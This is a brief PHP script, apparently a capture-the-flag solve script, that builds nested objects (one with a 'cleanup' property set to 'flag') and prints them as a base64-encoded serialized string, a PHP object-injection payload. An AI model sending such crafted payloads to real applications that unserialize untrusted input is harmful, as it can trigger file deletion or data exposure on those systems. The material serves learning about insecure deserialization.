<?php
class X {
    function __construct() {
        $this->cleanup = "flag";
    }
}

class Y {
    function __construct($x) {
        $this->secret = $x;
    }
}

$y = new Y(new Y(new X()));
echo base64_encode(serialize($y));
